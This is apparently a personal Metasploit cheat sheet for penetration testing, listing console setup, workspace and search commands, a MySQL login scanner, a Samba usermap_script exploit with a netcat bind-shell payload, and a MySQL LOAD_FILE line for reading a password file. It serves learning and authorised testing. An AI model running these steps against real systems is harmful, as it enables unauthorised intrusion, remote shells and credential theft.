# Start


    sudo service postgresql start  
    sudo msfdb init  
    sudo msfconsole  


# Workspace
   
    workspace -a [name]
    workspace [name]

- _-a_: add/create workspace

# Search

    search [name]
    search name:[name]

# Auxiliary/Exploit

    use auxiliary/[file path]
    options

- _options_: shows variables/options
- _set_: set variables
- _unset_: unset variables
- _check_: checks for vulnerability on specified host
- _exploit_: run
- _run_: run

## MySQL

Ex:

    use auxiliary/scanner/mysql/mysql_login
    options
    set RHOSTS [host]
    set USERNAME [username]
    set PASSWORD [password]
    exploit

## SAMBA

Ex:

    use auxiliary/scanner/smb/smb_version
    exploit
    use exploit/multi/samba/usermap_script
    set RHOSTS [host]
    set RPORT [port #]
    set PAYLOAD cmd/unix/bind_netcat

# MySQL

Open password file

    SELECT LOAD_FILE('[file name]');